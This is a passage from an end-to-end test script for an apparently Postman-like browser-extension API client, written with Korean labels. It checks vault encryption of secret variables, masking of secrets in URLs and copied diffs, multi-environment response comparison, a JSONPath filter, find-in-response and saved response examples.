    document.querySelector('button.top-ic[title="설정"]').click();
    await new Promise((r) => setTimeout(r, 200));
    const btn = [...document.querySelectorAll('.vault-actions .btn')].find((b) => b.textContent.includes('비밀번호로 암호화'));
    btn.click();
    await new Promise((r) => setTimeout(r, 200));
    const ins = [...document.querySelectorAll('.modal input[type=password]')];
    ins.forEach((i) => { i.value = 'correct-horse-9'; });
    [...document.querySelectorAll('.modal .btn-primary')].find((b) => b.textContent === '암호화').click();
    for (let i = 0; i < 60 && !vault.encrypted; i++) await new Promise((r) => setTimeout(r, 100));
    await new Promise((r) => setTimeout(r, 300));
    document.querySelectorAll('.modal .btn-primary').forEach((b) => b.textContent === '완료' && b.click());
    const st = await chrome.storage.local.get('vault');
    const sess = await chrome.storage.session.get('ssodaVaultKey');
    return { enc: !!(st.vault && st.vault.enc), plain: JSON.stringify(st.vault).includes(secret) || JSON.stringify(st.vault).includes('from-response-777'), session: !!sess.ssodaVaultKey };
  }, SECRET);
  await ev(page, () => setTimeout(() => location.reload(), 50));
  await sleep(700);
  await waitApp(page);
  await sleep(300);
  seen.length = 0;
  const r2 = await ev(page, async (base) => {
    const app = window.csApp;
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    const tab = app.newRequestTab({ url: base + '/auth', headers: [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }] }, 'after-reload');
    await new Promise((r) => setTimeout(r, 200));
    const res = await app.send(tab, { engine: 'browser' });
    return { locked: vault.locked, encrypted: vault.encrypted, status: res && res.status, dialog: !!document.querySelector('.modal') };
  }, BASE);
  const got = seen.find((s) => s.path === '/auth');
  assert(r1.enc && !r1.plain && r1.session, JSON.stringify(r1));
  assert(r2.encrypted && !r2.locked && r2.status === 200 && !r2.dialog && got && got.headers.authorization === 'Bearer ' + SECRET, JSON.stringify({ r2, got: got && got.headers.authorization }));
});

await check('잠근 뒤 보내면 비밀번호를 묻고, 틀리면 다시 묻고, 맞으면 그 값으로 보냄 · 환경 화면은 잠김 띠', async () => {
  seen.length = 0;
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    await vault.lock();
    const env = app.activeEnv();
    app.openEnvironment(env.id);
    await new Promise((r) => setTimeout(r, 300));
    const envTab = app.tabs.find((t) => t.type === 'environment' && t.refId === env.id);
    const envEl = app.views.get(envTab.id).el;
    const banner = !!envEl.querySelector('.vault-banner');
    const disabled = [...envEl.querySelectorAll('.kv-secret-input')].every((i) => i.disabled && i.value === '');
    const tab = app.newRequestTab({ url: base + '/auth', headers: [{ key: 'Authorization', value: 'Bearer {{token}}', enabled: true }] }, 'locked-send');
    await new Promise((r) => setTimeout(r, 200));
    const sending = app.send(tab, { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 300));
    const title = (document.querySelector('.modal .modal-title') || {}).textContent || '';
    const pw = document.querySelector('.modal input[type=password]');
    const ok = () => [...document.querySelectorAll('.modal .btn-primary')].find((b) => b.textContent === '잠금 해제');
    pw.value = 'wrong-password';
    ok().click();
    for (let i = 0; i < 60 && !/맞지 않습니다/.test(document.querySelector('.modal .field-err')?.textContent || ''); i++) await new Promise((r) => setTimeout(r, 100));
    const wrong = document.querySelector('.modal .field-err').textContent;
    pw.value = 'correct-horse-9';
    ok().click();
    const res = await sending;
    return { banner, disabled, title, wrong, status: res && res.status, locked: vault.locked };
  }, BASE);
  const got = seen.find((s) => s.path === '/auth');
  assert(r.banner && r.disabled, '잠김 띠·막힌 칸: ' + JSON.stringify(r));
  assert(/맞지 않습니다/.test(r.wrong) && r.status === 200 && !r.locked && got && got.headers.authorization === 'Bearer ' + SECRET, JSON.stringify({ r, got: got && got.headers.authorization }));
  return r.title;
});

await check('환경 복제: 복사본의 비밀 변수는 값이 같고 따로 바뀜 · 비밀번호 없애기 뒤 평문 보관', async () => {
  const r = await ev(page, async (secret) => {
    const app = window.csApp;
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    const env = app.activeEnv();
    app.duplicateEnvironment(env.id);
    const copy = app.state.environments[app.state.environments.length - 1];
    const a = env.variables.find((v) => v.key === 'token');
    const b = copy.variables.find((v) => v.key === 'token');
    const same = vault.get(b.id) === secret && a.id !== b.id;
    vault.set(b.id, 'copy-only-value');
    const apart = vault.get(a.id) === secret;
    await vault.removePassword();
    await vault.flushNow();
    const st = await chrome.storage.local.get('vault');
    app.deleteEnvironment(copy.id);
    app.deleteEnvironment(env.id);
    await new Promise((r) => setTimeout(r, 400));
    await vault.flushNow();
    const after = await chrome.storage.local.get('vault');
    return { same, apart, plainAgain: !!(st.vault && st.vault.plain) && !st.vault.enc, cleaned: !JSON.stringify(after.vault).includes(secret) };
  }, SECRET);
  assert(r.same && r.apart && r.plainAgain && r.cleaned, JSON.stringify(r));
});

const CMP_SECRET = 'prod-secret-key-7788';
await check('환경 비교: Send ▾ 에서 열어 고른 환경마다 한꺼번에 보내고 기준과 견줌 (상태·머리글·JSON 경로, 날짜·요청 ID 는 뺌) · 비밀 변수는 값으로 보내고 주소에선 가림 · 히스토리·변수 그대로', async () => {
  seen.length = 0;
  const r = await ev(page, async (base, secret) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
    const mk = (name, tag, vars) => {
      const e = app.createEnvironment(name);
      e.variables = vars.map(([key, value, sec], i) => ({ id: `cmpv_${tag}_${i}`, key, value: sec ? '' : value, enabled: true, description: '', ...(sec ? { secret: true } : {}) }));
      vars.forEach(([, value, sec], i) => sec && vault.set(`cmpv_${tag}_${i}`, value));
      return e;
    };
    const dev = mk('비교-개발', 'dev', [['host', base], ['stage', 'dev'], ['ver', '1'], ['key', 'dev-key']]);
    const p1 = mk('비교-운영1', 'p1', [['host', base], ['stage', 'prod'], ['ver', '2'], ['key', secret, true]]);
    const p2 = mk('비교-운영2', 'p2', [['host', base], ['stage', 'prod'], ['ver', '2'], ['key', 'p2-key']]);
    app.store.changed('environments');
    app.setActiveEnv(dev.id);
    const histBefore = app.store.state.history.length;
    const t = app.newRequestTab({
      method: 'GET', url: '{{host}}/cmp?stage={{stage}}&ver={{ver}}&k={{key}}',
      tests: { extract: [{ name: 'cmpStage', from: 'json', path: '$.stage', scope: 'env' }], assert: [{ target: 'status', op: 'eq', value: '200' }] },
    }, '비교 시험');
    await sleep(200);
    app.views.get(t.id).sendMore.click();
    await sleep(100);
    [...document.querySelectorAll('.menu .menu-item')].find((b) => b.textContent.includes('환경 비교')).click();
    await sleep(300);
    const ct = app.activeTab();
    const view = app.views.get(ct.id);
    ct.compare.envIds = [p1.id, dev.id, p2.id];
    ct.compare.baseId = dev.id;
    view.build();
    const chips = [...view.el.querySelectorAll('.cmp-chip.on')].map((c) => c.textContent);
    view.el.querySelector('.cmp-go').click();
    for (let i = 0; i < 200 && (view.running || !view.runs || !view.runs.every(Boolean)); i++) await sleep(50);
    const cards = [...view.el.querySelectorAll('.cmp-card')].map((c) => c.innerText.replace(/\s+/g, ' '));
    const d1 = view.diffOf(view.runs[1]);
    const d2 = view.diffOf(view.runs[2]);
    const out = {
      tabType: ct.type, tabName: ct.name, chips, cards, order: view.runs.map((x) => x.env.name), engine: view.engine,
      paths1: d1.body.diffs.map((x) => x.path), hdr1: d1.headers.map((x) => `${x.name}:${x.a}>${x.b}`), paths2: d2.body.diffs.map((x) => x.path),
    };
    // 목록의 "빼기": $.items[0].at → $.items[*].at (다른 번째도 함께), 키 이름 n 은 어느 깊이든
    const row = [...view.el.querySelectorAll('.cmp-table tr')].find((tr) => tr.textContent.includes('$.items[0].at'));
    row.querySelector('.cmp-act .link-btn').click();
    await sleep(50);
    app.views.get(ct.id).addIgnore('body', 'n');
    out.after = view.diffOf(view.runs[1]).body.diffs.map((x) => x.path);
    out.ignoreBody = ct.compare.ignoreBody;
    out.cards2 = [...view.el.querySelectorAll('.cmp-card')].map((c) => c.innerText.replace(/\s+/g, ' '));
    // 본문 나란히: 같은 경로끼리 한 행, 다른 곳은 색, 뺀 곳은 회색
    [...view.el.querySelectorAll('.cmp-mode .seg-btn')].find((b) => b.textContent === '본문 나란히').click();
    await sleep(50);
    const txt = (sel) => [...view.el.querySelectorAll(sel)].map((x) => x.textContent.trim());
    out.side = {
      rows: view.el.querySelectorAll('.cmp-row').length,
      del: txt('.cmp-cell.del .cmp-tx'), add: txt('.cmp-cell.add .cmp-tx'), ign: txt('.cmp-cell.ign .cmp-tx').length,
      stageRow: [...view.el.querySelectorAll('.cmp-row')].map((rw) => [...rw.querySelectorAll('.cmp-tx')].map((x) => x.textContent.trim())).find((c) => c[0] && c[0].startsWith('"stage"')),
    };
    // 차이 복사 (클립보드는 가로챔)
    let copied = '';
    navigator.clipboard.writeText = async (s) => {
      copied = s;
    };
    [...view.el.querySelectorAll('.cmp-detail-bar .btn')].find((b) => b.textContent.includes('차이 복사')).click();
    await sleep(150);
    delete navigator.clipboard.writeText;
    out.copied = copied;
    // 기준을 바꾸면 다시 보내지 않고 받은 응답끼리 다시 견줌 · 칩을 빼면 그 카드도 빠지고, 다시 넣으면 받은 응답이 다시 보임
    const pickBase = async (id) => {
      const sel = view.el.querySelector('.cmp-base select');
      sel.value = id;
      sel.dispatchEvent(new Event('change'));
      await sleep(50);
    };
    const cardTexts = () => [...view.el.querySelectorAll('.cmp-card')].map((c) => c.innerText.replace(/\s+/g, ' ').replace(/ http\S*/g, ''));
    await pickBase(p1.id);
    out.rebased = cardTexts();
    const chip = (name) => [...view.el.querySelectorAll('.cmp-chip')].find((c) => c.textContent.includes(name));
    chip('비교-운영2').click();
    await sleep(50);
    out.afterRemove = cardTexts().length;
    chip('비교-운영2').click();
    await sleep(50);
    await pickBase(dev.id);
    out.restored = cardTexts();
    out.histDelta = app.store.state.history.length - histBefore;
    out.captured = [dev, p1, p2].filter((e) => e.variables.some((v) => v.key === 'cmpStage')).length;
    return out;
  }, BASE, CMP_SECRET);
  const cmp = seen.filter((s) => s.path.startsWith('/cmp')).map((s) => new URL(s.path, 'http://x').searchParams.get('k')).sort();
  assert(r.tabType === 'compare' && r.tabName === '비교 · 비교 시험', r.tabType + ' ' + r.tabName);
  assert(r.chips.length === 3 && r.chips.some((c) => /비교-개발/.test(c) && /기준/.test(c)), JSON.stringify(r.chips));
  assert(JSON.stringify(r.order) === JSON.stringify(['비교-개발', '비교-운영1', '비교-운영2']) && r.engine === 'browser', JSON.stringify(r.order) + r.engine);
  assert(JSON.stringify(cmp) === JSON.stringify(['dev-key', 'p2-key', CMP_SECRET].sort()), '서버가 받은 k: ' + JSON.stringify(cmp));
  assert(/기준/.test(r.cards[0]) && /200 OK/.test(r.cards[0]) && /Tests 1\/1 통과/.test(r.cards[0]), r.cards[0]);
  assert(/기준과 다른 곳 7개/.test(r.cards[1]) && /기준과 다른 곳 7개/.test(r.cards[2]), r.cards[1] + ' / ' + r.cards[2]);
  assert(r.cards[1].includes('k=••••••••') && !r.cards.join(' ').includes(CMP_SECRET), '주소의 비밀 값을 가리지 않음: ' + r.cards[1]);
  assert(JSON.stringify(r.paths1) === JSON.stringify(['$.stage', '$.ver', '$.k', '$.n', '$.items[0].at', '$.items[1].at']), JSON.stringify(r.paths1));
  assert(JSON.stringify(r.hdr1) === JSON.stringify(['x-version:1>2']), '머리글 차이: ' + JSON.stringify(r.hdr1));
  assert(JSON.stringify(r.after) === JSON.stringify(['$.stage', '$.ver', '$.k']) && r.ignoreBody === '$.items[*].at\nn', JSON.stringify(r.after) + ' / ' + JSON.stringify(r.ignoreBody));
  assert(/기준과 다른 곳 4개/.test(r.cards2[1]), r.cards2[1]);
  assert(r.side.rows >= 15 && r.side.del.includes('"stage": "dev",') && r.side.add.includes('"stage": "prod",') && r.side.ign === 6, JSON.stringify(r.side));
  assert(JSON.stringify(r.side.stageRow) === JSON.stringify(['"stage": "dev",', '"stage": "prod",']), '같은 경로가 한 행에 있지 않음: ' + JSON.stringify(r.side.stageRow));
  assert(r.copied.includes('본문 $.stage: "dev" → "prod"') && r.copied.includes('머리글 x-version: 1 → 2') && r.copied.includes('k=••••••••') && !r.copied.includes(CMP_SECRET)
    && r.copied.includes('뺀 곳: $.items[*].at, n') && r.copied.includes('본문 $.k: "dev-key" → "••••••••"'), '복사한 글: ' + JSON.stringify(r.copied.slice(-320)));
  assert(/^비교-운영1 기준/.test(r.rebased[0]) && /^비교-개발 .*기준과 다른 곳 4개/.test(r.rebased[1]) && /^비교-운영2 .*기준과 다른 곳 1개/.test(r.rebased[2]), '기준 바꾸기: ' + JSON.stringify(r.rebased));
  assert(r.afterRemove === 2 && r.restored.length === 3 && /^비교-개발 기준/.test(r.restored[0]) && /기준과 다른 곳 4개/.test(r.restored[1]), `칩 빼기 ${r.afterRemove} · 되돌림 ${JSON.stringify(r.restored)}`);
  assert(r.histDelta === 0 && r.captured === 0, `히스토리 +${r.histDelta}, 꺼낸 값을 저장한 환경 ${r.captured}`);
  return r.cards2.map((c) => c.split(' http')[0]).join(' | ');
});

await check('환경 비교: POST 는 보내기 전에 묻고(취소하면 안 보냄) · 응답을 못 받은 환경은 "견주지 못함" · 요청 탭에서 고친 내용으로 다시 보냄', async () => {
  seen.length = 0;
  const r = await ev(page, async () => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const ct = app.activeTab();
    const view = app.views.get(ct.id);
    const src = app.compareSource(ct);
    src.tab.draft.method = 'POST';
    view.el.querySelector('.cmp-go').click();
    await sleep(200);
    const modal = document.querySelector('.modal');
    const title = modal ? modal.querySelector('.modal-title').textContent : '(확인창 없음)';
    if (modal) [...modal.querySelectorAll('button')].find((b) => b.textContent.trim() === '취소').click();
    await sleep(300);
    const runningAfterCancel = view.running;
    // 닫힌 포트를 쓰는 환경을 하나 더 (변수도 모자람)
    const bad = app.createEnvironment('비교-꺼진 서버');
    bad.variables = [{ id: 'cmpv_bad_0', key: 'host', value: 'http://127.0.0.1:1', enabled: true, description: '' }];
    app.store.changed('environments');
    ct.compare.envIds.push(bad.id);
    src.tab.draft.method = 'GET';
    src.tab.draft.url += '&extra=1';
    view.build();
    const notSent = [...view.el.querySelectorAll('.cmp-card')].map((c) => c.innerText.replace(/\s+/g, ' '))[3] || '';
    view.el.querySelector('.cmp-go').click();
    for (let i = 0; i < 300 && (view.running || !view.runs || !view.runs.every(Boolean)); i++) await sleep(50);
    const cards = [...view.el.querySelectorAll('.cmp-card')].map((c) => c.innerText.replace(/\s+/g, ' '));
    const d = view.diffOf(view.runs[3]);
    // 고른 환경 칩에서 빼면 다음에는 보내지 않는다
    return { title, runningAfterCancel, notSent, cards, failed: d && d.failed, n: view.runs.length };
  });
  const cmp = seen.filter((s) => s.path.startsWith('/cmp'));
  assert(/POST 요청을 3곳에/.test(r.title), '확인창: ' + r.title);
  assert(!r.runningAfterCancel, '취소했는데 보내는 중');
  assert(/비교-꺼진 서버 아직 보내지 않았습니다/.test(r.notSent), '새로 넣은 환경 카드: ' + r.notSent);
  assert(cmp.length === 3 && cmp.every((s) => s.method === 'GET' && s.path.includes('extra=1')), JSON.stringify(cmp.map((s) => s.method + ' ' + s.path)));
  assert(r.n === 4 && r.failed === 'other' && /응답 없음/.test(r.cards[3]) && /견주지 못함/.test(r.cards[3]) && /정의되지 않은 변수/.test(r.cards[3]), JSON.stringify(r.cards[3]));
  return r.cards[3].slice(0, 90);
});

await check('환경 비교: 사이드바에서 열어도 요청 탭이 열려 있으면 그 탭의 지금 내용으로, 탭을 닫으면 저장된 요청으로 · 요청 이름을 바꾸면 비교 탭 이름도', async () => {
  const r = await ev(page, async () => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const { normalizeRequest } = await import(chrome.runtime.getURL('js/model.js'));
    app.store.state.collections.push({
      id: 'col_cmp', name: '비교 컬렉션', description: '', auth: { type: 'none' }, variables: [],
      items: [{ id: 'cmp_item', type: 'request', name: '저장된 요청', request: normalizeRequest({ method: 'GET', url: '{{host}}/cmp?saved=1' }) }],
    });
    app.store.changed('collections');
    app.openItem('cmp_item');
    await sleep(200);
    const rt = app.activeTab();
    rt.draft.url = '{{host}}/cmp?live=1'; // 저장하지 않은 고침
    app.openCompare({ itemId: 'cmp_item' }); // 사이드바 메뉴와 같은 호출
    await sleep(200);
    const ct = app.activeTab();
    const live = app.compareSource(ct);
    const out = { type: ct.type, live: live && live.live, liveUrl: live && live.draft.url };
    app.renameItem('cmp_item', '바뀐 이름');
    out.name = ct.name;
    await app.closeTab(rt.id, { force: true });
    const saved = app.compareSource(ct);
    out.savedLive = saved && saved.live;
    out.savedUrl = saved && saved.draft.url;
    return out;
  });
  assert(r.type === 'compare' && r.live === true && r.liveUrl === '{{host}}/cmp?live=1', JSON.stringify(r));
  assert(r.name === '비교 · 바뀐 이름', '이름: ' + r.name);
  assert(r.savedLive === false && r.savedUrl === '{{host}}/cmp?saved=1', JSON.stringify(r));
});

/* ---------------- 응답 도구 (JSONPath 필터 · 찾기 · 비교 탭 · 응답 예제) ---------------- */
// 칸에 실제로 치는 것(Input.insertText)과 Ctrl+F 같은 키(Input.dispatchKeyEvent)는 포커스가 있어야 해서 포커스를 흉내 낸다
await send('Emulation.setFocusEmulationEnabled', { enabled: true }, page.sessionId);
const pressKey = async (key, code, vk, modifiers = 0) => {
  await send('Input.dispatchKeyEvent', { type: 'rawKeyDown', key, code, windowsVirtualKeyCode: vk, modifiers }, page.sessionId);
  await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code, windowsVirtualKeyCode: vk, modifiers }, page.sessionId);
};

await check('응답 도구: JSONPath 필터 — 맞는 값만(19자리 그대로) · 치는 동안 칸에 포커스 유지 · 틀린 경로는 까닭 · Tests 탭에 확인·꺼내기 줄로 · 다시 보내도 유지 · 지우면 원래대로', async () => {
  const id = await ev(page, async (base) => {
    const app = window.csApp;
    const tab = app.newRequestTab({ url: base + '/rt/items' }, '응답 도구 필터');
    await new Promise((r) => setTimeout(r, 200));
    await app.send(tab, { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 200));
    const input = app.views.get(tab.id).response.el.querySelector('input.resp-filter');
    if (input) input.focus();
    return input ? tab.id : null;
  }, BASE);
  assert(id, 'JSON 응답의 Body 에 필터 칸(input.resp-filter)이 없음');
  await send('Input.insertText', { text: '$.items[*].id' }, page.sessionId);
  await sleep(600);
  const r = await ev(page, async (id) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const tab = app.tabs.find((t) => t.id === id);
    const rv = app.views.get(id);
    const el = rv.response.el;
    const q = (s) => el.querySelector(s);
    const code = () => (q('.body-content pre') || {}).textContent || '';
    const bar = () => (q('.filter-bar') || {}).textContent || '';
    const set = async (v) => {
      const i = q('input.resp-filter');
      i.value = v;
      i.dispatchEvent(new Event('input', { bubbles: true }));
      await sleep(450);
    };
    const out = { focus: !!(document.activeElement && document.activeElement.classList.contains('resp-filter')), value: q('input.resp-filter').value, code1: code(), bar1: bar() };
    await set('$.items[(');
    out.err = bar();
    await set('$.items[0].name');
    q('.filter-ast').click();
    await sleep(100);
    out.assert = tab.draft.tests.assert.slice(-1)[0];
    out.sub = rv.sub;
    await set('$.items[0].id');
    q('.filter-cap').click();
    await sleep(100);
    out.extract = tab.draft.tests.extract.slice(-1)[0];
    await app.send(tab, { engine: 'browser' });
    await sleep(300);
    out.afterSend = { value: q('input.resp-filter').value, code: code() };
    q('.filter-clear').click();
    await sleep(200);
    out.cleared = { value: q('input.resp-filter').value, code: code() };
    return out;
  }, id);
  assert(r.focus && r.value === '$.items[*].id', '치는 동안 칸이 포커스를 잃음: ' + JSON.stringify({ focus: r.focus, value: r.value }));
  assert(/\[\s*1234567890123456789,\s*2\s*\]/.test(r.code1) && !r.code1.includes('kim'), '거른 결과: ' + r.code1);
  assert(/결과 2개/.test(r.bar1), r.bar1);
  assert(/닫히지 않았습니다/.test(r.err), '틀린 경로: ' + r.err);
  assert(r.assert && r.assert.target === 'json' && r.assert.path === '$.items[0].name' && r.assert.op === 'eq' && r.assert.value === 'kim' && r.sub === 'tests', JSON.stringify(r.assert) + ' ' + r.sub);
  assert(r.extract && r.extract.from === 'json' && r.extract.path === '$.items[0].id' && r.extract.name === 'id', JSON.stringify(r.extract));
  assert(r.afterSend.value === '$.items[0].id' && r.afterSend.code.trim() === '1234567890123456789', JSON.stringify(r.afterSend));
  assert(r.cleared.value === '' && r.cleared.code.includes('"name": "kim"'), JSON.stringify(r.cleared).slice(0, 200));
});

await check('응답 도구: 찾기 — 본문을 누르고 Ctrl+F 로 열림, 개수·Enter·Shift+Enter, 대소문자·정규식, 칠한 곳, Esc 로 닫힘 · 주소 칸의 Ctrl+F 는 가로채지 않음', async () => {
  const id = await ev(page, async (base) => {
    const app = window.csApp;
    const tab = app.newRequestTab({ url: base + '/rt/items' }, '응답 도구 찾기');
    await new Promise((r) => setTimeout(r, 200));
    await app.send(tab, { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 200));
    app.views.get(tab.id).response.el.querySelector('.body-content').focus();
    return tab.id;
  }, BASE);
  const st = () => ev(page, (id) => {
    const el = window.csApp.views.get(id).response.el;
    const hl = CSS.highlights.get('ssoda-find');
    const cur = CSS.highlights.get('ssoda-find-cur');
    return {
      bar: !!el.querySelector('.find-bar'), count: (el.querySelector('.find-count') || {}).textContent || '',
      focus: !!(document.activeElement && document.activeElement.classList.contains('find-input')),
      hl: hl ? hl.size : 0, cur: cur ? [...cur].map((x) => x.toString()) : [],
    };
  }, id);
  await pressKey('f', 'KeyF', 70, 2);
  await sleep(200);
  const s0 = await st();
  await send('Input.insertText', { text: 'KIM' }, page.sessionId);
  await sleep(400);
  const s1 = await st();
  await ev(page, (id) => window.csApp.views.get(id).response.el.querySelector('.find-case').click(), id);
  await sleep(300);
  const s2 = await st();
  await ev(page, (id) => {
    const el = window.csApp.views.get(id).response.el;
    el.querySelector('.find-case').click();
    el.querySelector('.find-re').click();
    const i = el.querySelector('.find-input');
    i.value = '"name": "\\w+"';
    i.dispatchEvent(new Event('input', { bubbles: true }));
    i.focus();
  }, id);
  await sleep(400);
  const s3 = await st();
  await pressKey('Enter', 'Enter', 13);
  await sleep(150);
  const s4 = await st();
  await pressKey('Enter', 'Enter', 13, 8);
  await sleep(150);
  const s5 = await st();
  // 찾기 막대를 연 채 다시 보내면 새 응답에서 다시 찾아 칠한다
  await ev(page, async (id) => {
    const app = window.csApp;
    await app.send(app.tabs.find((t) => t.id === id), { engine: 'browser' });
    await new Promise((r) => setTimeout(r, 300));
    const i = app.views.get(id).response.el.querySelector('.find-input');
    if (i) i.focus();
  }, id);
  const s5b = await st();
  await pressKey('Escape', 'Escape', 27);
  await sleep(150);
  const s6 = await st();
  await ev(page, (id) => window.csApp.views.get(id).el.querySelector('.url-input input').focus(), id);
  await pressKey('f', 'KeyF', 70, 2);
  await sleep(200);
  const s7 = await st();
  assert(s0.bar && s0.focus, 'Ctrl+F 로 찾기 막대가 열리지 않음: ' + JSON.stringify(s0));
  assert(s1.count === '1/1' && s1.hl === 1 && JSON.stringify(s1.cur) === '["kim"]', '대소문자 무시: ' + JSON.stringify(s1));
  assert(/없음/.test(s2.count) && s2.hl === 0, '대소문자 구분: ' + JSON.stringify(s2));
  assert(s3.count === '1/2' && JSON.stringify(s3.cur) === '["\\"name\\": \\"kim\\""]', '정규식: ' + JSON.stringify(s3));
  assert(s4.count === '2/2' && JSON.stringify(s4.cur) === '["\\"name\\": \\"lee\\""]', 'Enter: ' + JSON.stringify(s4));
  assert(s5.count === '1/2', 'Shift+Enter: ' + JSON.stringify(s5));
  assert(s5b.bar && s5b.count === '1/2' && s5b.hl === 2, '다시 보낸 뒤: ' + JSON.stringify(s5b));
  assert(!s6.bar && s6.hl === 0, 'Esc: ' + JSON.stringify(s6));
  assert(!s7.bar, '주소 칸에서 Ctrl+F 를 가로챔');
});

await check('응답 도구: 5MB 넘는 응답 — 앞부분만 보이다가, 찾으면 전체에서 찾아 그 부분으로 옮겨 보여 줌(줄 번호 이어짐) · 처음 줄을 찾으면 다시 앞으로', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const tab = app.newRequestTab({ url: base + '/rt/big' }, '응답 도구 큰 응답');
    await sleep(200);
    await app.send(tab, { engine: 'browser' });
    await sleep(300);
    const rv = app.views.get(tab.id).response;
    const el = rv.el;
    const first = () => {
      const g = el.querySelector('.cv-gutter');
      return g ? Number(g.textContent.split('\n')[0]) : null;
    };
    const pre = () => (el.querySelector('.body-content pre') || {}).textContent || '';
    const count = () => (el.querySelector('.find-count') || {}).textContent || '';
    const out = { note: (el.querySelector('.win-note') || {}).textContent || '', first0: first(), end0: pre().includes('NEEDLE-END') };
    rv.openFind();
    const i = el.querySelector('.find-input');
    const t0 = performance.now();
    i.value = 'needle-end';
    i.dispatchEvent(new Event('input', { bubbles: true }));
    for (let k = 0; k < 60 && count() !== '1/1'; k++) await sleep(50);
    out.ms = Math.round(performance.now() - t0);
    out.count = count();
    out.first1 = first();
    out.end1 = pre().includes('NEEDLE-END');
    const cur = CSS.highlights.get('ssoda-find-cur');
    const range = cur && [...cur][0];
    const box = el.querySelector('.body-content').getBoundingClientRect();
    const rr = range && range.getBoundingClientRect();
    out.visible = !!rr && rr.height > 0 && rr.top >= box.top - 1 && rr.bottom <= box.bottom + 1;
    out.cur = range ? range.toString() : '';
    i.value = 'row 000001 ';
    i.dispatchEvent(new Event('input', { bubbles: true }));
    for (let k = 0; k < 60 && first() !== 1; k++) await sleep(50);
    out.first2 = first();
    out.count2 = count();
    rv.closeFind();
    return out;
  }, BASE);
  assert(/일부만/.test(r.note) && r.first0 === 1 && !r.end0, '처음 화면: ' + JSON.stringify(r));
  assert(r.count === '1/1' && r.end1 && r.first1 > 1000 && r.visible && r.cur === 'NEEDLE-END', '찾은 곳으로 옮기기: ' + JSON.stringify(r));
  assert(r.first2 === 1 && r.count2 === '1/1', '다시 앞으로: ' + JSON.stringify(r));
  return `찾기 ${r.ms} ms, 옮긴 구간이 ${r.first1}번째 줄부터`;
});

await check('응답 도구: 비교 탭 — 같은 탭에서 다시 보내면 바로 전 응답과 견줌(바뀐 경로·머리글, 같은 19자리 ID 는 같음) · 빼기 · 오류 응답은 기준이 되지 않음 · 본문 나란히', async () => {
  const r = await ev(page, async (base) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const tab = app.newRequestTab({ url: base + '/rt/items?v=1' }, '응답 도구 비교');
    await sleep(200);
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    const el = app.views.get(tab.id).response.el;
    const tabBtn = () => el.querySelector('.subtab[data-sub="diff"]');
    const rows = () => [...el.querySelectorAll('.cmp-table tbody tr')].map((tr) => tr.textContent);
    const out = { before: !!tabBtn() };
    tab.draft.url = base + '/rt/items?v=2';
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    out.label = tabBtn() ? tabBtn().textContent : '';
    if (!tabBtn()) return out;
    tabBtn().click();
    await sleep(100);
    const sel = el.querySelector('select.rd-against');
    out.against = sel ? sel.selectedOptions[0].textContent : '';
    out.rows = rows();
    const row = [...el.querySelectorAll('.cmp-table tbody tr')].find((tr) => tr.textContent.includes('$.meta.at'));
    if (row) row.querySelector('.cmp-act .link-btn').click();
    await sleep(100);
    out.ignore = tab.respDiff && tab.respDiff.ignoreBody;
    out.rows2 = rows();
    out.label2 = tabBtn().textContent;
    tab.draft.url = 'http://127.0.0.1:1/x';
    await app.send(tab, { engine: 'browser' });
    await sleep(100);
    out.errTab = !!tabBtn();
    tab.draft.url = base + '/rt/items?v=1';
    await app.send(tab, { engine: 'browser' });
    await sleep(200);
    tabBtn().click();
    await sleep(100);
    out.rows3 = rows();
    [...el.querySelectorAll('.cmp-mode .seg-btn')].find((b) => b.textContent === '본문 나란히').click();
    await sleep(100);
    out.side = [...el.querySelectorAll('.cmp-row')].map((rw) => [...rw.querySelectorAll('.cmp-tx')].map((x) => x.textContent.trim())).find((c) => c[0] && c[0].startsWith('"name": "park"'));
    return out;
  }, BASE);
  assert(!r.before, '처음 받은 응답에 비교 탭이 있음');
  assert(/비교/.test(r.label) && /\(3\)/.test(r.label) && /이전 응답/.test(r.against), JSON.stringify({ label: r.label, against: r.against }));
  const joined = (r.rows || []).join(' | ');
  assert(joined.includes('$.items[1].name') && joined.includes('"park"') && joined.includes('"lee"') && joined.includes('$.meta.at') && joined.includes('x-ver'), joined);
  assert(!joined.includes('1234567890123456789'), '같은 19자리 ID 가 차이로 나옴: ' + joined);
  assert(r.ignore === '$.meta.at' && !(r.rows2 || []).join(' ').includes('$.meta.at') && /\(2\)/.test(r.label2), JSON.stringify({ ignore: r.ignore, rows2: r.rows2, label2: r.label2 }));
  assert(r.errTab === false, '오류 응답에 비교 탭이 있음');
  const j3 = (r.rows3 || []).join(' | ');
  assert(j3.includes('"park"') && j3.includes('"lee"'), '오류 뒤의 기준이 그 앞 응답(v=2)이 아님: ' + j3);
  assert(r.side && r.side[1] === '"name": "lee",', '본문 나란히: ' + JSON.stringify(r.side));
});

const RT_SECRET = 'rt-secret-key-5566';
await check('응답 도구: 응답 예제 — 저장 ▾ → 예제로 저장(비밀 변수 값·Set-Cookie 값 가림, 19자리 그대로) · 예제 보기·지금 응답과 비교·이름 바꾸기·지우기 · 새로 연 탭의 빈 응답 화면 · 백업·Postman·저장소에는 가린 값만', async () => {
  const r = await ev(page, async (base, secret) => {
    const app = window.csApp;
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const { vault } = await import(chrome.runtime.getURL('js/secrets.js'));
